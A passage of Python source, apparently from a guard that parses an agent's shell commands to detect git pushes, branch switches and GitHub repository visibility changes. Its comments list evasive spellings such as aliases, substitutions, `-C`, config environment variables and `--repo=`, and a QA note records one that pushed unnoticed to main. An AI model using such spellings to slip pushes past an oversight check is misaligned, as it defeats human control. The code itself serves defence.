            method, endpoint, fields, _, inputs, _ = gh_api_options(arguments[1:])
            if method.upper() in GH_API_READS:
                continue
            names = [field.partition("=")[0] for field in fields]
            if endpoint.strip("/") == "graphql":
                query = next((f.partition("=")[2] for f in fields if f.startswith("query=")), None)
                if inputs or "=@" in " ".join(fields) or any(map(unread, fields)):
                    blind = True
                elif query is not None and (changes := gql_visibility(query)) is not False:
                    if changes is None:
                        blind = True
                    else:
                        found.add("")
                continue
            if not ({n.lower() for n in names} & {"visibility", "private"} or inputs
                    or any(map(unread, names))):  # fmt: skip
                continue
            # The repository itself only (0.1.80, R3-2: a write under it, `repos/o/r/<more>`,
            # changes no visibility): by name, plainly; spelled otherwise (`repos//o/r`,
            # `./repos/…`), or by its id (`repositories/<id>`), one it doesn't name.
            parts = API_URL.sub("", endpoint).strip("/").split("/")
            steps = [part for part in parts if part not in {"", "."}]
            head = steps[0].lower() if steps else ""
            if head == "repos" and len(steps) == 3 and not xargs:
                named = "/".join(steps[1:3])
                plain = steps == parts and not ("{" in named or ":" in named or unread(named))
                found.add(github_name(named) if plain and parts[0] == "repos" else "")
            elif (
                unread(endpoint)
                or xargs
                or (head == "repos" and len(steps) < 3)
                or (head == "repositories" and len(steps) == 2)
            ):
                found.add("")
    return found, blind


def gh_checks(arguments: list[str]) -> bool:
    """gh's arguments that only read: a group of GH_CHECKED and one of GH_CHECKS right after it
    (an option between them is read as no verb), or `gh api` with no method but GET or HEAD, no
    field and no input, of no GraphQL."""
    if any(NAMES_ENV.search(value) for value in gh_formats(arguments)):
        return False
    if len(arguments) >= 2 and arguments[0] in GH_CHECKED:
        return arguments[1] in GH_CHECKS or tuple(arguments[:2]) in GH_CHECKS_MORE
    if arguments[:1] == ["api"]:
        method, endpoint, fields, _, inputs, _ = gh_api_options(arguments[1:])
        return (
            (not method or method.upper() in GH_API_READS)
            and not fields
            and not inputs
            and bool(endpoint)
            and endpoint.strip("/") != "graphql"
        )
    return False


def git_reads(arguments: list[str]) -> bool:
    """git's arguments that only read: a reading subcommand without GIT_WRITING, or a listing
    of branches or remotes (none made, changed or removed); no option before it (-c, -C)."""
    if not arguments or arguments[0].startswith("-"):
        return False
    sub, rest = arguments[0], arguments[1:]
    if sub in GIT_READING:
        return not any(names_option(word, GIT_WRITING) for word in rest) and not any(
            "O" in word for word in short_options(rest)
        )
    if sub in GIT_READING_LISTS:
        return all(word in GIT_READING_LISTS[sub] for word in rest)
    return False


def discarded_output(words: list[str]) -> bool:
    """Whether every output redirected among these words goes to /dev/null or to another of the
    command's outputs (2>&1): nothing written."""
    for at, word in enumerate(words):
        if not isinstance(word, Redirecting) or ">" not in word:
            continue
        target = word.lstrip("0123456789").lstrip(">")
        after = words[at + 1 : at + 3]
        if target:
            if target != "/dev/null":
                return False
        elif after[:1] == ["/dev/null"] and not isinstance(after[0], Separator):
            continue
        elif not (
            len(after) == 2
            and isinstance(after[0], Separator)
            and after[0] == "&"
            and not isinstance(after[1], Separator | Redirecting)
            and after[1].isdigit()
        ):
            return False
    return True


def names_option(word: str, options: tuple[str, ...]) -> bool:
    """Whether a word is one of these options: a long one however shortened (getopt's and
    git's abbreviations: --outp=x for --output), a short one with its value attached or not
    (-Ox), one of find's whole (-exec, not -executable)."""
    name = word.split("=", 1)[0]
    return any(
        name.startswith("--") and len(name) > 2 and option.startswith(name)
        if option.startswith("--")
        else word.startswith(option)
        if len(option) == 2
        else word == option
        for option in options
    )


def short_options(words: list[str]) -> list[str]:
    """The words that are short options, together or not (-uo: -u -o)."""
    return [word for word in words if word.startswith("-") and not word.startswith("--")]


def one_substitution(word: str) -> str:
    """What a word is when it is one command substitution, whole: "current" when it asks git
    for the checkout's branch (CURRENT; see current_query), "other" for any other (MADE_UP);
    text that reads as one, though quoted (`'$(git branch --show-current)'`), taken so too. ""
    when it is not one."""
    if word in {MADE_UP, CURRENT}:
        return "current" if word == CURRENT else "other"
    if word.startswith("`") and word.endswith("`") and len(word) > 1:
        if "`" in word[1:-1]:
            return ""
        return "current" if current_query(word[1:-1]) else "other"
    if not (word.startswith("$(") and word.endswith(")")):
        return ""
    depth = 0
    for index, char in enumerate(word[1:], 1):
        depth += {"(": 1, ")": -1}.get(char, 0)
        if depth == 0:
            if index != len(word) - 1:
                return ""
            return "current" if current_query(word[2:-1]) else "other"
    return ""


# What a query of the checkout's branch may be made of: words of letters and hyphens, apart.
QUERY_TEXT = re.compile(r"[ \t]*[A-Za-z-]+(?:[ \t]+[A-Za-z-]+)*[ \t]*")


def current_query(body: str) -> bool:
    """Whether what a substitution runs asks git for the checkout's branch, and nothing else:
    `git branch --show-current`, `git rev-parse --abbrev-ref HEAD` or `git symbolic-ref
    --short HEAD`, each with `-q` (`--quiet`) too, its options in any order."""
    if len(body) > 64 or not QUERY_TEXT.fullmatch(body):
        return False
    words = body.split()
    if len(words) < 3 or words[0] != "git" or words[1] not in CURRENT_QUERIES:
        return False
    options, head = CURRENT_QUERIES[words[1]]
    rest = words[2:]
    if head:
        if rest[-1] != "HEAD":
            return False
        rest = rest[:-1]
    quiet = [word for word in rest if word in QUIET]
    return len(quiet) <= 1 and len(set(rest)) == len(rest) and set(rest) - QUIET == options


def captured(epoch: int) -> str:
    """What a variable set to the checkout's branch (CURRENT) holds: when it was set."""
    return f"{CURRENT}\x00{epoch}"


CAPTURED = re.compile(re.escape(CURRENT) + r"\x00[0-9]+")
CURRENTS = re.compile(re.escape(CURRENT) + r"(?:\x00([0-9]+))?")


DESTINATION_STOPS = re.compile(r"\$\(|\$\{|[`)}:]")


def destination(refspec: str) -> str:
    """The part of a refspec after its last `:` outside a substitution or a variable's braces
    (`${B:-main}`: one word), all of it without one."""
    if "$(" not in refspec and "`" not in refspec and "${" not in refspec:
        return refspec.rpartition(":")[2]
    depth, braces, quoted, last = 0, 0, False, -1
    for found in DESTINATION_STOPS.finditer(refspec):
        char = found.group()
        if char == "`":
            quoted = not quoted
        elif char == "$(":
            depth += 1
        elif char == ")" and depth:
            depth -= 1
        elif char == "${":
            braces += 1
        elif char == "}" and braces:
            braces -= 1
        elif char == ":" and not depth and not braces and not quoted:
            last = found.start()
    return refspec[last + 1 :]


def resolved(word: str, value_of: Callable[[str], str | None], zsh: bool = False) -> str:
    """A word with the variables the line set put in (`$NAME`, `${NAME}`); one it did not set
    stays (`$NAME`: not known), and so does the whole word when it would be longer than
    MOST_VALUE (no branch's name is). In zsh, one a modifier or a subscript follows (`$B:t`,
    `$B[2]`) stays too: what that makes of it is not read here."""
    if "$" not in word:
        return word
    pieces, at, size = [], 0, 0
    for found in VARIABLE.finditer(word):
        if zsh and ZSH_AFTER.match(word, found.end()):
            continue
        value = value_of(found.group(1) or found.group(2))
        if value is None:
            continue
        pieces += [word[at : found.start()], value]
        size += found.start() - at + len(value)
        if size > MOST_VALUE:
            return word
        at = found.end()
    if not pieces or size + len(word) - at > MOST_VALUE:
        return word
    return "".join(pieces) + word[at:]


def expansions(
    words: list[str], values: Callable[[str], tuple[str, ...]], tally: "Tally"
) -> list[list[str]]:
    """The words a simple command runs once the line's variables are put in: one list for each
    value a loop's variable takes (`for b in x y`), at most MOST_VALUES (past them, those
    stay unknown); a word a value went into split at its spaces, as the shell splits what it
    puts in unquoted (an empty one is no word). What they make is counted in `tally` as it is
    made (TooComplexError past its budget)."""
    if not any("$" in word for word in words):
        return [words]
    looped = {
        name
        for word in words
        if "$" in word
        for found in VARIABLE.finditer(word)
        if len(values(name := found.group(1) or found.group(2))) > 1
    }
    combinations: list[dict[str, str]] = [{}]
    for name in sorted(looped):
        combinations = [{**done, name: value} for done in combinations for value in values(name)]
        if len(combinations) > MOST_VALUES:
            combinations = [{}]
            break
    found = []
    for combination in combinations:

        def value_of(name: str, chosen: dict[str, str] = combination) -> str | None:
            said = values(name)
            return chosen.get(name, said[0] if len(said) == 1 else None)

        run = []
        for word in words:
            put = resolved(word, value_of, tally.modifiers)
            # Split where unquoted (`$B`), and gone when empty, unless part of it is quoted
            # (`""$B`); a quoted one (`"$B"`) is one word, even empty.
            made = [put] if put == word or not isinstance(word, Splitting) else put.split()
            if isinstance(word, Splitting) and put != word:  # (What is left unread splits still.)
                made = [Splitting(piece) if UNSETTLED.search(piece) else piece for piece in made]
            made = made or ([""] if getattr(word, "quoted", False) else [])
            tally.expands(len(put), len(made))
            run += made
        found.append(run)
    return found


# push.default's values, and git's words for true and false (a value of its own: `Pushing`).
MODES = frozenset({"nothing", "matching", "simple", "upstream", "tracking", "current"})
TRUE = frozenset({"true", "yes", "on", "1"})
FALSE = frozenset({"false", "no", "off", "0", ""})


def git_config_pushes(config: dict[str, str | None]) -> tuple[list[str], bool, bool, str | None]:
    """What configuration given on the command line says a push updates: refspecs
    (`remote.<name>.push`), every branch (`push.default=matching`, a mirror remote), or not
    known (a value that is not in the command line; a file it includes, an upstream it sets);
    and push.default, when given."""
    refspecs, every, unknown, mode = [], False, False, None
    for key, value in config.items():
        if key.startswith("remote.") and key.endswith(".push"):
            if value is None:
                unknown = True
            else:
                refspecs.append(value)
        elif key.startswith("remote.") and key.endswith(".mirror"):
            if value is None or value.lower() not in TRUE | FALSE:
                unknown = True
            every = every or (value or "").lower() in TRUE
        elif key == "push.default":
            mode = value.lower() if value is not None else None
            if value is None:
                unknown = True
            elif value.lower() == "matching":
                every = True
            elif value.lower() not in {"nothing", "current", "upstream", "simple", "tracking"}:
                unknown = True
        elif (
            key == "include.path"
            or (key.startswith("includeif.") and key.endswith(".path"))
            or (key.startswith("branch.") and key.endswith(".merge"))
        ):
            unknown = True
    return refspecs, every, unknown, mode


def environment_config(env: dict[str, str]) -> dict[str, str | None]:
    """git configuration given through the environment (GIT_CONFIG_COUNT and its keys and
    values; GIT_CONFIG_PARAMETERS, whose push and alias settings are not read here: not known;
    another file for the user's or the system's, GIT_CONFIG_GLOBAL and GIT_CONFIG_SYSTEM: not
    read here)."""
    found: dict[str, str | None] = {}
    parameters = env.get("GIT_CONFIG_PARAMETERS", "").lower()
    if "push" in parameters:
        found["remote.?.push"] = None
    if "alias." in parameters:
        found["alias.?"] = None
    if "GIT_CONFIG_GLOBAL" in env or "GIT_CONFIG_SYSTEM" in env:
        found["include.path"] = None
    for name, key in env.items():
        if name.startswith("GIT_CONFIG_KEY_"):
            found[key.lower()] = env.get("GIT_CONFIG_VALUE_" + name.removeprefix("GIT_CONFIG_KEY_"))
    return found


@dataclass
class Git:
    """A `git …` invocation: its folder (after `-C`), its configuration (`-c`, `--config-env`,
    the environment's; keys in lower case), its command with what follows, and whether it
    works on another repository than its folder's (`--git-dir`, `--work-tree`, GIT_DIR)."""

    folder: str
    config: dict[str, str | None]
    rest: list[str]
    elsewhere: bool
    moved: bool = False  # Its folder is another than the shell's (`-C`).
    zsh: bool = False  # zsh's modifiers may be in its words (`$B:t`: Tally.modifiers).
    epoch: int = -1  # Its line's Line.epoch: a variable set to CURRENT then is its branch.
    currents: bool = False  # Whether CURRENT in its words is what a substitution made.

    def key(self) -> tuple:
        rest = tuple((word, type(word).__name__) for word in self.rest)
        return (self.folder, tuple(sorted(self.config.items())), rest,
                self.elsewhere, self.moved, self.zsh, self.epoch, self.currents)  # fmt: skip


def git_command(
    words: list[str], env: dict[str, str], cwd: str, tally: "Tally | None" = None
) -> Git | None:
    """A `git …` invocation read from its words; None without a command. Its moves to another
    folder (`-C`) count in `tally`."""
    config: dict[str, str | None] = dict(environment_config(env))
    elsewhere = bool(env.get("GIT_DIR") or env.get("GIT_WORK_TREE"))
    folder, index = cwd, 1
    while index < len(words) and words[index].startswith("-"):
        word = words[index]
        name, _, value = word.partition("=")
        if name in GIT_VALUED and not value and index + 1 < len(words):
            index += 1
            value = words[index]
        if name == "-C" and value:  # (git goes there as the system does: a link's `..` too.)
            folder = tally.moved(folder, value, True) if tally else expanded(folder, value, True)
        elif name == "-c" and value:
            key, has, setting = value.partition("=")
            config[key.lower()] = setting if has else "true"
        elif name == "--config-env" and value:
            config[value.partition("=")[0].lower()] = None  # In a variable: not known.
        elif name in {"--git-dir", "--work-tree"}:
            elsewhere = True
        index += 1
    if index >= len(words):
        return None
    modifiers = bool(tally and tally.modifiers)
    rest = [git_named(words[index]), *words[index + 1 :]]  # (Its command as git runs it.)
    return Git(folder, config, rest, elsewhere, folder != cwd, modifiers)


def switch_of(arguments: list[str]) -> tuple[str, str] | None:
    """What `git checkout`/`git switch` with these arguments does to the branch its checkout is
    on: ("new", name) makes that branch and switches to it; ("switched", name), `git switch`
    of one branch with options that change nothing of where, goes there (or fails); and
    ("branch?", name), `git checkout` so, goes there if git has that branch (else it restores
    a file of that name, or goes to that commit: Push.bare_check); ("to", name) may switch to
    `name` (a branch, or for `checkout` a file it restores instead: not known here);
    ("unknown", "") switches to one it does not name (`-`, `@{-1}`); None switches nothing
    (files after `--`)."""
    command, rest = arguments[0], arguments[1:]
    creating = (
        {"-b", "-B", "--orphan"} if command == "checkout" else {"-c", "-C", "--create", "--orphan"}
    )
    for index, word in enumerate(rest):
        if word == "--":
            break
        name, _, value = word.partition("=")
        made = BRANCH_MAKES.fullmatch(word)
        if made and made[1] in ({"b", "B"} if command == "checkout" else {"c", "C"}):
            branch = made[2] or (rest[index + 1] if index + 1 < len(rest) else "")
            return ("new", branch) if branch else ("unknown", "")  # (`-qb x`, `-bx`.)
        if name in creating:
            branch = value or (rest[index + 1] if index + 1 < len(rest) else "")
            return ("new", branch) if branch else ("unknown", "")
    options = rest[: rest.index("--")] if "--" in rest else rest
    if "-" in options or any(word.startswith("@{-") for word in options):
        return ("unknown", "")
    named = [word for word in options if not word.startswith("-")]
    if command == "checkout" and "--" in rest:
        return None  # Files restored (from that commit): no switch.
    if not named:
        return None
    if {"-t", "--track"} & set(options) and "/" in named[0]:
        return ("to", named[0].split("/", 1)[1])  # A branch made after the remote's.
    flags = [word for word in options if word.startswith("-")]
    if (
        len(named) == 1
        and BRANCH_NAME.fullmatch(named[0])
        and all(flag in SWITCH_FLAGS or flag.startswith("--conflict=") for flag in flags)
    ):
        return ("switched" if command == "switch" else "branch?", named[0])
    return ("to", named[0])


# Options of `git switch` and `git checkout` that take no value and change nothing of where they
# go (not `-p`, `--detach`, `-t`; nor several letters at once: `-fd`).
SWITCH_FLAGS = frozenset(
    {"-f", "--force", "-m", "--merge", "-q", "--quiet", "--progress", "--no-progress",
     "--guess", "--no-guess", "--recurse-submodules", "--no-recurse-submodules",
     "--ignore-other-worktrees", "--discard-changes", "--overwrite-ignore",
     "--no-overwrite-ignore"}
)  # fmt: skip
# A branch's name as a switch is read for (plain: no variable, glob, `~`, `^`, `:` or `@{`).
BRANCH_NAME = re.compile(r"(?!-)[A-Za-z0-9._/+-]+")


def renamed_or_made(arguments: list[str]) -> tuple[str, str] | None:
    """What `git branch` with these arguments does: ("made", name) makes a branch, without
    switching to it; ("renamed", name) may rename the checkout's own branch to `name`."""
    rest = arguments[1:]
    named = [word for word in rest if not word.startswith("-")]
    if {"-m", "-M", "--move"} & set(rest):
        return ("renamed", named[-1]) if named else None
    listing = {"-d", "-D", "--delete", "-c", "-C", "--copy", "--list", "-l", "-a", "-r",
               "--all", "--remotes", "--show-current", "-v", "-vv", "--merged", "--no-merged",
               "--contains", "--no-contains", "--points-at", "-u", "--set-upstream-to",
               "--unset-upstream", "--edit-description", "--format", "--sort"}  # fmt: skip
    if listing & {word.partition("=")[0] for word in rest} or not named:
        return None
    return ("made", named[0])


def pointed(arguments: list[str]) -> tuple[str, str] | None:
    """What `git symbolic-ref` with these arguments does to the checkout's branch: ("to",
    name) points HEAD at that branch; ("unknown", "") at a ref not a branch, or changes
    another symbolic ref; None reads one (or deletes one: HEAD cannot be)."""
    named, valued = [], False
    for word in arguments[1:]:
        if valued:
            valued = False
        elif word == "-m":
            valued = True
        elif not word.startswith("-") or word == "-":
            named.append(word)
        elif word in {"-d", "--delete"}:
            return None
    if len(named) < 2:
        return None
    if named[0] == "HEAD" and named[1].startswith("refs/heads/") and len(named[1]) > 11:
        return ("to", named[1].removeprefix("refs/heads/"))
    return ("unknown", "")


def push_of(git: Git) -> Push | None:
    """The `git push` a git invocation runs (the line's variables put in its words), or
    None; `git subtree push` and `git send-pack` push too."""
    if UNSETTLED.search(git.rest[0]):
        return Push(unknown=True)  # A command in a variable or a substitution: maybe a push.
    if git.rest[0] == "subtree":
        return subtree_push(git)
    if git.rest[0] == "send-pack":
        return send_pack(git)
    if git.rest[0] != "push":
        alias = git.config.get(f"alias.{git.rest[0].lower()}", "")
        if (
            alias is None
            or any(word in alias.lower() for word in PUSHING)
            or "alias.?" in git.config
        ):
            return Push(unknown=True)  # An alias that may push: what, not known.
        return None
    push, positional, valued = Push(), [], False
    deleting = dry = tags = False
    given_repo: str | None = None  # (`--repo`'s: the repository when no word names one.)
    for word in git.rest[1:]:
        if valued:
            valued = False
            given_repo = word if given_repo == "" else given_repo
            continue
        if word.startswith("--"):
            name = word.split("=", 1)[0]
            if name == "--repo":
                given_repo = word.split("=", 1)[1] if "=" in word else ""
            push.forced = push.forced or name in {"--force", "--force-with-lease"}
            deleting = deleting or name == "--delete"
            dry = (dry or name == "--dry-run") and name != "--no-dry-run"  # The last one wins.
            tags = tags or name == "--tags"
            if name in PUSH_ALL:
                push.branches = None
            if name in PUSH_REWRITES:
                push.rewrites = True
                push.prunes = push.prunes or name != "--delete"
                if name in {"--prune", "--mirror"}:
                    push.branches = None  # Whatever the remote has that this side has not.
            valued = name in PUSH_VALUED and "=" not in word
            continue
        if word.startswith("-") and len(word) > 1:
            for at, letter in enumerate(word[1:], 1):
                if letter == "o":  # `-o <option>`, or `-o<option>`: the rest is its value.
                    push.rewrites = push.prunes = True
                    valued = at == len(word) - 1
                    break
                push.forced = push.forced or letter == "f"
                deleting = deleting or letter == "d"
                dry = dry or letter == "n"
            continue
        positional.append(word)
    push.rewrites = push.rewrites or deleting or "push.pushoption" in git.config
    push.prunes = push.prunes or "push.pushoption" in git.config
    # (QA's F1 on 2c2d8297: `git push --repo=<repository>`, git's repository argument when
    # none is given, read as the folder's own remote, pushed to the owner's main at once.)
    push.remote = positional[0] if positional else given_repo or ""
    push.folder = git.folder
    if (
        not positional
        and given_repo is not None
        and (not given_repo or UNSETTLED.search(given_repo))
    ):
        push.unknown = True  # (`--repo` with no value read, or one the line makes.)
    push.redirected = git.elsewhere or any(
        key.startswith(("url.", "remote.", "branch.")) for key in git.config
    )
    refspecs, every, unknown, push.mode = git_config_pushes(git.config)
    push.unknown = unknown
    if positional and isinstance(positional[0], Splitting) and UNSETTLED.search(positional[0]):
        push.unknown = True  # A remote in a variable, unquoted: it may hold refspecs too.
    if every:
        push.branches = None
    # Every word that is not an option counts as a refspec but the remote's (its name, or a
    # variable that holds it, names no branch of its own).
    heads = read_refspecs(push, [*positional[1:], *refspecs], git)
    if dry:
        push.rewrites = push.prunes = False
        return push  # It updates nothing.
    configured = len(positional) <= 1 and not tags
    if deleting or refspecs:
        push.unknown = push.unknown or push.made_up  # Which one it deletes: not known.
        if refspecs and configured and not deleting:  # (The repository's are pushed too.)
            return bare(push, git, False, True)
        return push  # What it updates is all in its words.
    return bare(push, git, heads, configured)


def bare(push: Push, git: Git, heads: bool, configured: bool = False) -> Push:
    """A push of its folder's branch (`HEAD`, the checkout's branch as git said it, or no
    refspec at all: `configured`), as such."""
    if push.made_up and git.moved:
        push.unknown = True  # A substitution runs where the shell is, not in `-C`'s folder.
    if configured or push.current or heads:
        push.bare_in = git.folder  # Where its folder's branch goes.
        push.configured = configured
        push.unknown = push.unknown or git.elsewhere  # Another repository's: not known.
    return push


def read_refspecs(push: Push, words: list[str], git: Git) -> bool:
    """What these refspecs update, into `push`: a branch they name, every branch of the same
    name on both sides (`:`), the checkout's branch as a substitution asks git for it (current,
    also as a variable the line set then: Line.epoch), or not known (another substitution, a
    variable, a glob). Whether one is `HEAD` (the folder's branch)."""
    heads = False
    for word in words:
        push.forced = push.forced or word.startswith("+")
        spec = word.lstrip("+")
        if spec == ":":
            push.branches = None  # Every branch of the same name on both sides (as `--all`).
            continue
        if spec.startswith(":"):
            push.rewrites = True  # Nothing pushed to it: it is deleted.
        target = destination(spec)
        whole = one_substitution(spec)
        named = pushed_branch(target) if MADE_UP in target else ""
        if git.currents and (whole == "current" or named in {CURRENT, captured(git.epoch)}):
            push.made_up = push.current = True  # As `HEAD`: its folder's branch (asked of git).
            push.mapped = push.mapped or ":" not in spec
            continue
        if whole:
            push.made_up = push.unknown = True  # What another substitution makes: not known.
            continue
        unread = CURRENTS.sub("", word) if git.currents else word  # (A branch's name: no space.)
        if isinstance(word, Splitting) and UNSETTLED.search(unread):
            push.unknown = True  # Unquoted, what it holds may be several refspecs: not known.
            continue
        if git.zsh and ZSH_MODIFIED.search(word):
            push.unknown = True  # (`$B:t`, `$B[2]`: what zsh makes of B, not read here.)
            continue
        if MADE_UP in target or "$(" in target or "`" in target:
            push.unknown = True  # A part of a substitution: not known.
            continue
        if UNREADABLE.search(target):
            push.unknown = True  # A variable, a glob: not known.
            continue
        branch = pushed_branch(target)
        if branch in {"HEAD", "@"}:
            heads = True
        elif push.branches is not None and (
            branch in DEFAULT_BRANCHES or len(push.branches) < MOST_BRANCHES
        ):
            push.branches.add(branch)  # (Past MOST_BRANCHES, only the default's are kept.)
    return heads


# `git subtree`'s options that take a value; `git send-pack`'s.
SUBTREE_VALUED = frozenset({"-P", "--prefix", "-m", "--message", "-b", "--branch", "--onto",
                            "--annotate"})  # fmt: skip
SEND_PACK_VALUED = frozenset({"--receive-pack", "--exec", "--push-option"})


def subtree_push(git: Git) -> Push | None:
    """`git subtree push … <repository> <ref>`: it pushes to `<ref>` (`refs/heads/<ref>`, or
    `<commit>:<ref>`); None for its other commands."""
    positional, valued = [], False
    for word in git.rest[1:]:
        if valued:
            valued = False
        elif word.startswith("-") and len(word) > 1:
            valued = word.split("=", 1)[0] in SUBTREE_VALUED and "=" not in word
        else:
            positional.append(word)
    if positional[:1] != ["push"]:
        return None
    push = Push(unknown=len(positional) < 3)  # (Without its ref: not read here.)
    push.forced = any(word in {"-f", "--force"} for word in git.rest)
    repository = positional[1] if len(positional) > 1 else ""
    if isinstance(repository, Splitting) and UNSETTLED.search(repository):
        push.unknown = True  # A repository in a variable, unquoted: it may hold its ref too.
    return bare(push, git, read_refspecs(push, positional[2:], git))


def send_pack(git: Git) -> Push:
    """`git send-pack [<host>:]<directory> [<ref>…]`: as `git push` reads its refspecs; with
    none (or `--all`, `--mirror`), every branch of the same name on both sides; refspecs it
    reads from its input (`--stdin`): not known."""
    push, positional, valued, dry = Push(), [], False, False
    for word in git.rest[1:]:
        if valued:
            valued = False
            continue
        if word.startswith("-") and len(word) > 1:
            name = word.split("=", 1)[0]
            push.forced = push.forced or name.startswith("--force") or name == "-f"
            if name in {"--all", "--mirror"}:
                push.branches = None
            push.rewrites = push.rewrites or name in {"--mirror", "--push-option"}
            push.prunes = push.prunes or name in {"--mirror", "--push-option"}
            dry = dry or name in {"--dry-run", "-n"}
            push.unknown = push.unknown or name == "--stdin"
            valued = name in SEND_PACK_VALUED and "=" not in word
            continue
        positional.append(word)
    if positional and isinstance(positional[0], Splitting) and UNSETTLED.search(positional[0]):
        push.unknown = True  # A repository in a variable, unquoted: it may hold refs too.
    if len(positional) <= 1:
        push.branches = None
    heads = read_refspecs(push, positional[1:], git)
    return push if dry else bare(push, git, heads)


# In text read loosely: what may take a command to another folder, git to another repository,
# or the folder's checkout to another branch (bash runs the lines before one it cannot parse).
ELSEWHERE = re.compile(
    r"\b(?:cd|pushd|popd|eval|source|exec|function|checkout|switch|symbolic-ref|branch"
    r"|worktree|update-ref)\b"
    r"|(?:^|[\s;&|(`])\.\s|-C|GIT_DIR|GIT_WORK_TREE|--git-dir|--work-tree|\(\s*\)"
)
# And what may make a word a command that pushes (an alias), or set where pushes go (`git …
# config`): every push of such text is not known.
ALIASING = re.compile(r"\balias\b|\bBASH_ALIASES\b|\b[gs]?aliases\b")


def aliases_named(text: str) -> bool:
    """Whether a text names an alias (ALIASING), read only where it holds the word's letters."""
    return ("alias" in text or "ALIAS" in text) and ALIASING.search(text) is not None


CONFIG_WORD = re.compile(r"\bconfig\b")


def loose_pushes(command: str, cwd: str) -> list[Push]:
    """The pushes of text the shell would not parse (an unclosed quote), read loosely: in each
    stretch up to a separator, the words after the first `push` that follows its first `git`
    (with nothing between them: git's options, an alias, are not read here). A bare one is
    judged by the line's folder, unless the text may go elsewhere first (no `cd` or `-C` is
    read here: ELSEWHERE). Not known where it pushes: one whose words name a variable or run
    a command (no variable is read here), a `push` after a `git` of an earlier stretch
    (`git -C "$(cd x && pwd)" push`) or before this one's, or after a command a variable
    names (`$G push`), any in text that defines an alias, and every one in text that runs
    `git … config`."""
    found, elsewhere, gits = [], bool(ELSEWHERE.search(command)), False
    aliased = bool(ALIASING.search(command)) and "push" in squashed(command)
    configures = False
    for stretch in FLOOR_ENDS.split(command):
        git = GIT_WORD.search(stretch)
        configures = configures or bool(git and CONFIG_WORD.search(stretch, git.end()))
        if git and gits and PUSH_WORD.search(stretch, 0, git.start()):
            found.append(Push(unknown=True))  # (`g push … $(git …)`: g, an alias, not read.)
        push = PUSH_WORD.search(stretch, git.end()) if git else PUSH_WORD.search(stretch)
        if push and not git and UNSETTLED.search(stretch, 0, push.start()):
            found.append(Push(unknown=True))  # (`$G push`: a command a variable names.)
            continue
        if not push or not (git or gits):
            gits = gits or bool(git)
            continue
        gits, rest = True, stretch[push.end() :].split()
        # (Their names in any case or spelling, as the system finds them: `XARGS git push`.)
        runs_it = {
            folded(word) for word in re.findall(r"[\w.+-]+", stretch[: git.start()] if git else "")
        }
        if (
            not git
            or stretch[git.end() : push.start()].strip()
            or UNSETTLED.search(" ".join(rest))
            or runs_it & (FEEDERS | {"env", "find", "sudo"})  # Words or a folder of their own.
        ):
            found.append(Push(unknown=True))
            continue
        given = filter(None, (word.strip("'\"`()\\") for word in rest))
        words = ["git", push.group(), *given]  # (`push`, or `send-pack`: as such.)
        git_push = git_command(words, {}, cwd)
        if git_push and (found_push := push_of(git_push)):
            if found_push.bare_in is not None and (not cwd or elsewhere):
                found_push.bare_in, found_push.unknown = None, True
            found.append(found_push)
    for push in found:
        push.unknown = push.unknown or configures
    return found + ([Push(unknown=True)] if aliased else [])


def shell_script(words: list[str], position: int) -> str | None:
    """The command line a shell's `-c` runs: the first word after that option that is no
    option of its own (nor the `--` that ends them)."""
    for index in range(position + 1, len(words)):
        word = words[index]
        if word.startswith("-") and not word.startswith("--") and "c" in word:
            return next((later for later in words[index + 1 :] if not later.startswith("-")), None)
    return None


@dataclass
class Tally:
    """What reading a line and the lines in it found (their pushes), and how much it read: the
    characters of each line, the moves to another folder, what its variables made."""

    text: str = ""
    start: str = ""
    shell: str = ""  # The shell running the line, when not bash or sh (zsh: Codex's).
    pushes: list[Push] = field(default_factory=list)
    read: int = 0
    moves: int = 0
    made: int = 0
    made_words: int = 0
    names: tuple[dict[str, int], dict[str, int]] | None = None
    places: dict[str, int] | None = None
    placing: bool = True
    # Branches checkouts and switches may have gone to: in lines a command runs, or in the
    # background (`aside`, for every push of the line); at the line's top (`top`, for the
    # pushes of the lines its commands run). Each with whether one went somewhere not named.
    parsed: dict[int, tuple[str, Any]] = field(default_factory=dict)
    knowing: dict[str, bool] = field(default_factory=dict)
    aside: set[str] = field(default_factory=set)
    aside_unknown: bool = False
    top: set[str] = field(default_factory=set)
    top_unknown: bool = False
    background: bool = False  # A job runs in the background (`&`): in no order with the rest.
    here: str | None = None  # Where code being read (read_code) started: `$PWD`, if there.
    # How cd reads `..` where the line being read starts (Line.physical, Line.physical_unsure).
    modes: tuple[bool, bool] = (False, False)
    # Whether a line zsh runs handed this one to another shell (Tally.modifiers).
    outer_zsh: bool = False
    saying: dict[str, bool] = field(default_factory=dict)
    currents: bool = False  # Whether CURRENT's second character is in no word of the line.
    # What the line may do to where pushes go, besides what it says of each: set git's push
    # configuration (`git config`), a branch's upstream (`git branch -u`, a branch made: Push.
    # upstreams_set), delete or rename a branch a checkout then names (Push.bare_check).
    config_set: bool = False
    upstreams_set: bool = False
    unbranched: bool = False
    # What the aliases git's configuration has that switch run, by folder and name (judged).
    aliases: dict[tuple[str, str], tuple | None] = field(default_factory=dict)

    def named(self) -> tuple[dict[str, int], dict[str, int]]:
        if self.names is None:
            self.names = named(self.text)
        return self.names

    def says(self, word: str) -> bool:
        """Whether a word of the line says `word` (in lower case), however it is quoted
        (squashed): asked of the line once a word, as each command may ask it."""
        if word not in self.saying:
            self.saying[word] = word in squashed(self.text)
        return self.saying[word]

    def parse(self, text: str) -> tuple[list[tuple[str, list[str]]], list[str]] | None:
        """shell_commands of a text, once each (by the text itself)."""
        known = self.parsed.get(id(text))
        if known is None or known[0] is not text:
            known = self.parsed[id(text)] = (text, shell_commands(text))
        return known[1]

    def known(self, name: str) -> bool:
        """Whether the line sets `name` in one place only, the one being read: every other
        word of the line that names it reads it (`$NAME`) or is given to a command that cannot
        set it (placed); and IFS, which splits what a variable holds, is not named."""
        if name in self.knowing:
            return self.knowing[name]
        every, read = self.named()
        if self.placing and self.places is None:
            self.places = placed(self.text, self.parse)
            self.placing = self.places is not None
        if self.places is None or every.get("IFS"):
            known = False
        else:
            known = every.get(name, 0) == read.get(name, 0) + self.places.get(name, 0) + 1
        self.knowing[name] = known
        return known

    def here_known(self) -> bool:
        """Whether `$PWD` is the folder a command runs in: the line names PWD only to read it."""
        every, read = self.named()
        return not every.get("IFS") and every.get("PWD", 0) == read.get("PWD", 0)

    def homed(self) -> bool:
        """Whether the user's git configuration may be another file than the one asked of git
        (config_entries): the line names HOME or XDG_CONFIG_HOME but to read them."""
        every, read = self.named()
